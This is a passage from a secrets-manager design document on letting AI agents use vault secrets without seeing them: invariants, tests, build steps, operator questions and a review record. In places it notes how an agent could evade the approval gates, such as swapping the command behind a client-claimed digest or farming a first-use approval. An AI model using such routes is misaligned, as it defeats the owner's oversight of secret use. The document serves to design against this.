  - **I-46** Filing `access.request` confirms nothing; an agent can neither list nor decide; a request never changes
    policy; approval happens only through `grant.create` with its gates.
  - **I-47** The child's environment never contains `CREDMGR_TOKEN`, `CREDMGR_AGENT_TOKEN` or any `cmt_`/`cma_` value
    unless the vault entry a reference names holds one; `-e` and `--env-file` values that are bearers are refused.
- **I-13:** §5.5.
- **CLI:** `crates/cli/tests/run.rs` against a real broker: every source (RUN-1 to RUN-5); precedence; RUN-9's
  environment, read back by the child (`env -0`); masking of raw, percent-encoded and JSON-escaped values across a
  read boundary, the short-value note, `--no-mask`; template file mode, location and deletion on exit, SIGTERM and
  SIGINT, the stale-directory sweep; exit codes of RUN-15; `--timeout`; `--wait` with a pending approval; signal
  forwarding; no value on `run`'s own stdout/stderr or in argv (`ps` of the child).
- **Endpoint matrix:** §4.6's section.
- **E2E journey** (`v2/scripts/e2e-journey.sh`): create a use-only project; issue a `use` token; `credmgr run --
  printenv NAME` shows `[masked:NAME]`; the same with `--no-mask` shows the value to the terminal only; a Guarded
  critical entry waits, is approved with "Allow until the vault locks", the second run does not wait, a lock voids it.
- **Real MCP host:** `crates/cli/tests/mcp_integration.rs::use_without_reveal_end_to_end_from_a_real_mcp_client`
  spawns the real `credmgr mcp` with a `use`-only agent token: `credmgr_refs` lists the entry, `credmgr_get` is refused
  with U-14's remedy, the test then runs `credmgr run` with the reference as the agent would, and asserts that the
  secret's bytes (raw, percent-encoded, JSON-escaped, base64) appear in **no byte** the MCP server wrote to its stdout.
  Plus a manual row in `RELEASE_VERIFICATION.md`: the same in Claude Code, transcript searched for the value.

### 8.2 Order and sizes (register row S01)

| Step | Content | Size | Depends on |
|---|---|---|---|
| S01-a | Core: `Capability::Use`, `implied`, R1, grants, `AgentSecrets`, `agent_ceiling`, `agent_may_see`, `cmref` parser; U-17, U-18 | M | — |
| S01-b | Broker: the five ops, §4.5's changes, session approval memory, audit per item, limits, retired-number record (R-12), switchboard rows; broker and isolation tests | L | S01-a |
| S01-c | CLI: `credmgr run`, `credmgr ref --cmref`, `credmgr requests` (list, deny; approve opens `credmgr grant --request`) | M | S01-b |
| S01-d | MCP: two tools, descriptions, `FORBIDDEN_OPS`, I-13; generated prompt, `CREDMGR.md`, `AGENT_CONTRACT.md`, KB | S | S01-b |
| S01-e | App: §4.6 screens, bridge rows, drift guards, fixture broker | M | S01-b |
| S01-f | Defaults: `vault.newNodeAgentSecrets` live in `node.create`, what's-new card, the e2e journey, the real-MCP test, corpus updates | S | S01-c, S01-d, S01-e |

Each step is one reviewable change; S01-a lands first because every later rule calls it. Total: L–XL, the register's
S01 estimate, honestly; S01-b is the largest single step.

### 8.3 The smallest variant that still delivers ADR-177 item 2

ADR-177 item 2's intent is that an agent can make a program use a secret without the secret entering the model's
context. The smallest build that delivers it, offered as an option (§9 Q-7), not chosen silently:

| Keep | Drop to 2.1 | What is lost |
|---|---|---|
| `Capability::Use`, `agentSecrets`, `vault.newNodeAgentSecrets`, U-8/U-9/U-14, `entry.refs`, `entry.use`, name and id references, `credmgr run` with `-e`, `--env-file`, `--agent`, masking, RUN-14 with **Allow once** only, the two-ops wire rows, `credmgr_refs`, the rewritten `credmgr_get`, I-40…I-45, I-47 | `access.request`, `access.request_list`, `access.request_decide`, `credmgr_request_secret` (I-46); number references and `retiredRefHighWater` (R-12); `--template`, `--stdin`, `--fd`; session memory | an agent that is refused cannot file a request (it says so in its own output, and the owner acts by hand); no `cmref:#1042`; programs that need a file or a pipe for their secret wait for 2.1; Guarded high/critical uses ask every time |

Counts in the small variant: broker ops 111 → 113 (114 with ADR-179), MCP tools 22 → 23, no format change from
`retiredRefHighWater`. Size: about M–L instead of L–XL (S01-b roughly halves; S01-c loses the template and pipe code
and its tests).

---

## 9. Open questions for the operator

Each question can be answered yes/no or by picking a listed option. The recommendation is first.

- **Q-1. An MCP tool that runs commands (`credmgr_run`)?** ADR-153 listed one; this document recommends against it.
  *Recommended: no tool in 2.0.0* (§5.4); a profile-bound executor later, with its own design. If answered **yes**:
  the vault's MCP server gains arbitrary command execution as the user for any client without a shell, `"_run"` cannot
  be a forbidden fragment, and §5.4's airlock argument must be overruled in an ADR.
- **Q-2. Command-bound, time-boxed approvals** ("this command, this entry, N hours")? *Recommended: no.* The command
  is the client's claim (T-7): an agent can present an approved command's digest with a different command, so the
  binding would be a promise the broker cannot keep. RUN-14's **Allow until the vault locks** (requester + entry, no
  command) is the honest form. If answered **yes**: the sheet must say "as the program reports it" on the command and
  the feature waits for the verified executor of §6.2 to mean anything.
- **Q-3. TOTP codes for use-only agents.** Today `totp.code` needs `reveal`, so a use-only agent loses
  `credmgr_totp_code` (a decision this document makes; it was not in ADR-177). *Recommended: keep it so*; the agent
  injects a code with `?totp`. If answered **let `use` allow `totp.code` on Open and Guarded nodes**: a six-digit code
  enters the model's context (short-lived), and U-8/U-14 and I-40 change.
- **Q-4. Masking default in an interactive terminal.** *Recommended: on everywhere, `--no-mask` explicit.* Option:
  off when `run`'s own stdout is a terminal. Cost of the option: the owner's interactive runs show values on screen,
  and an agent that drives a terminal sees them.
- **Q-5. Session memory on Guarded nodes** (RUN-14). *Recommended: offered as an explicit "Allow until the vault
  locks" button, agent tokens only, at most 8 hours.* Options: (a) no memory at all, every Guarded high/critical use
  asks; (b) as recommended. (a) is safer and noisier.
- **Q-6. Refusing a token presented from another project's folder** is decided in 30_TOKENS_AND_AGENT_SCOPE.md Q-6
  (30 A-15 refuses it for every op, not only `entry.use` and `entry.reveal`); *recommended: yes.* This document relies on
  that refusal in RUN-7a and T-16; if 30's answer is no, those two fall back to recording the anomaly and counting the
  denial only.
- **Q-7. 2.0.0 scope: the full design or the small variant of §8.3?** *Recommended: the full design if S01 fits the
  release window, else the small variant*; the small variant loses requests, number references, file and pipe
  injection and session memory, and saves roughly a third of S01.
- **Q-8. New projects default to `agentSecrets: use`** (ADR-174 item 1, applied by U-13). Confirm that this applies
  also to projects the importer creates (35_IMPORT_FROM_OTHER_MANAGERS.md §4.1 creates them with `agentAccess: none`,
  so it matters only after the owner opens one to agents). *Recommended: yes.*

---

## Connections

| Document | Relation | Becomes wrong when this is built |
|---|---|---|
| `06_ACCESS_GRAPH.md §1`, `§3` | the rules and the capability table | §1 R1 ("blocks reveal/update only"); §3 "Seven capabilities", the cwd-scope and token capability lists |
| `10_API_AND_MCP.md §1.4`, `§3.1`, `§3.2`, `§4.1` | wire, tools, forbidden list, op count | §1.4 "Values appear only in `entry.reveal` and `totp.code` responses"; §3.1 "22 tools"; §3.2 (new bullet, first non-human-only entry); op totals |
| `17_AIRLOCK_AND_LLM.md §1`, `§2`, `§5` | invariant A-5, security levels, the prompt | A-5 "values appear in exactly two response types"; §2 table (a `use` column); §5.2 prompt text |
| `05_THREAT_MODEL.md §4`, `§7` | attack matrix, accepted risks | new rows T-1..T-12; K-25 moves from "open" to "mitigated for use-only nodes" |
| `03_DATA_MODEL.md §1`, `§3`, `§6` | node policy, entry refs, grant scope type | the policy fields; "never reused" for refs (true only after R-12); `('read'\|'reveal'\|'notes')[]` gains `use` |
| `13_TEST_PLAN.md §3`, `§4` | property and isolation tests | "28 of 28" coverage line; I-40..I-47 added |
| `18_ENDPOINT_INDEX.md §1.2`, `§3`, `§4` | index rows | new rows of §4.6 |
| `08_FIELD_MODEL.md §2` | free-text labels | none; R-8 relies on it |
| `21_RELEASE_AND_INTEGRITY.md §4` | updater (unrelated surface, cited for A-6) | none |
| `AGENT_CONTRACT.md`, `LLM_KB.md` | agent-facing text | §2 and §5 tables; regenerated KB |
| 28_IPC_AND_PEER_IDENTITY.md | peer identity for a future verified executor (§6.2) | — |
| 30_TOKENS_AND_AGENT_SCOPE.md | token scope and owner-token binding that `run` relies on (§3.2) | — |
| 31_FORMAT_VERSIONING_AND_UPGRADE.md | the downgrade rule for `agentSecrets` (§7) | — |
| ADR-174 item 29 | confirm-before-showing scope | extended to `use` (§3.6) |

## Source

ADR-019, ADR-025, ADR-042, ADR-072, ADR-077, ADR-079, ADR-083, ADR-084, ADR-088, ADR-098, ADR-121, ADR-135,
ADR-140–143, ADR-146, ADR-150, ADR-153–156, ADR-164, ADR-172–177 in `14_DECISIONS.md`; register row S01 and M06 in
`OPEN_WORK_REGISTER.md`; the code cited in "Today in code", read on branch `docs/phase2-designs` on 2026-11-27.
Conventions compared (for shape only): secret-reference URIs and process injection in widely used secret-management
CLIs (`op://vault/item/field` with `op run`, `doppler run`, `infisical run`), RFC 3986 percent-encoding, and the
`env`/`timeout` exit-code conventions (124-127).

## Review record (2026-11-27)

Adversarial second pass by a reviewer who did not write the first draft. Citations were sampled against the worktree
at `97ae7d3`: `registry.rs:104-111`, `:177-186`, `:201-246`, `:311-319`; `access.rs:115-127`, `:181-185`;
`scope.rs:68-80`, `:159-172`, `:276-307`; `ops.rs:1065-1076`, `:1250-1263`, `:1500-1518`, `:1643-1662`, `:4592`,
`:4768-4799`, `:6229`, `:6318`; `quick_ops.rs:451`; `state.rs:672`, `:2328-2335`; `durable.rs:426-429`;
`manifest.rs:33-34`; `names.rs:106`; `fields.rs:379-396`; `rate_limit.rs:13-14`, `:33-43`; `tools.rs:451-646`;
`i13_tool_registry.rs:21-32`, `:394-425`; `cli/src/main.rs:740-750`. All held except those corrected below.

| Challenged | Found | Changed |
|---|---|---|
| U-10's citation for the project login's capability set | `scope.rs:112-118` is `is_project_login`; the set is minted at `ops.rs:2575-2586` | citation added |
| Node id shape (`n_` + 8 hex) | ids are `[a-z0-9][a-z0-9_-]{0,15}`; the app makes `n_` + 12 hex; entry ids are `e_` + 12 hex | R-3, R-6 and every example corrected; id-over-label precedence and pre-decoding split stated |
| "`entry.use` is executor-only" | unenforceable: the broker cannot tell `credmgr run` from any socket client, so `entry.use` returns values to any caller holding `use` | U-1, RUN-12, §4.2 and §6.3 rewritten around what is enforced (capability, approval, rate limit, audit, no MCP tool); `via=run` removed from the audit detail |
| §6.3's security claim | "does not put the value into any answer an AI agent reads" was false (T-8) | claim rewritten; final wording in §6.3 |
| I-13 and an `executor` op on `FORBIDDEN_OPS` | the existing completeness test fails for any forbidden op not `human_only` | §5.5 names the two test changes and a new assertion |
| RUN-6 identity table vs 30_TOKENS_AND_AGENT_SCOPE.md | (a) folder callers resolve a project only under `vault.folderScope = scope`; new vaults use `recognise` (Global / `list`, resolves nothing); (b) agents connected per 30 A-8 have no token in their shell; (c) the owner's login now needs 30's binding | table rewritten; `--agent <public id>` added (30 A-7 rules); bound-login rows and `credmgr session` rows added; RUN-7 and RUN-7a |
| `--keep-env` | a one-flag confused deputy (T-6) with no need: the caller already holds its bearer | removed; bearer-shaped `-e` / `--env-file` values refused |
| Template sweep at start | zero-overwriting files in a planted `credmgr-run-*` directory could destroy a hard-linked user file | sweep only unlinks, checks owner/mode/name, never follows links; overwrite only through `run`'s own descriptor (RUN-4, T-14) |
| Guarded "first use, then free until lock" | farmable by a benign first command; for token-less callers the key is shared by every process in the folder | memory is an explicit owner choice, agent tokens only, 8 h cap (RUN-14, T-13, Q-5) |
| Q-2 keyed by `argvSha256` | the digest is client-supplied, so it binds nothing | Q-2 recommendation reversed to no |
| R-11 ordering | an entry reached only by an entry grant could make siblings answer `capability_not_held` | rule restated by listability |
| `access.request` flooding | the token-less fallback could file | refused to it (§4.3, T-15) |
| Masking limits | exit status, timing, files, git, network not all listed | RUN-11 lists them |
| Audit `cmd=` | client claims presented as facts | renamed `claimed_cmd` / `claimed_argv` |
| Isolation numbers | I-33…I-40 collided with 28–32's range | renumbered I-40…I-47 |
| Counts | 111 → 116 ops, 22 → 24 tools, no new wire code | stand; 117 with ADR-179 stated; small variant 113 / 23 |
| On-disk format | not stated against 31 F4 | §7 table: five format-affecting changes |
| Percent-encoding and look-alike references | `canonical_name` folds look-alikes; labels and names are unique canonically; only reachable nodes are candidates | stands, with the split-before-decode rule made explicit |
| `?totp` and seeds | `entry.use` never stages or returns a seed; the code expires if its step passes before pickup | stands |
| Silent decisions | losing `credmgr_totp_code`; no `credmgr_run` tool; default `use` for imported projects | made Q-3, Q-1, Q-8 |
| Foundation review, applied 2026-11-27 | wire codes 30 after 29 and 31; 30 B-5's `credmgr run` barrier; state paths owned by `credmgr-paths`; fail-closed rule (32 §3); format-3 inventory | §4 error sentence; RUN-6 rows and RUN-7 in 30's words; token-file path via `credmgr_paths::StatePaths`; §7 platform note and Format column; Q-9 on the peer reading of B-5 |
| Reconciliation with 30 | `run --agent` ambiguity and `CREDMGR_TOKEN` not presented (A-7a); A-15 refusal of a token from another project's folder for every op; the barrier's reach (B-5); Q-9 open | RUN-6 (A-7a, exit 125, token not presented); RUN-7a, T-16, identity table agent row and §9 Q-6 (A-15, pointer to 30's Q-6); identity table `run` row (requester vs above-requester argv rule); RUN-7 definite (B-5); Q-9 answered and removed |

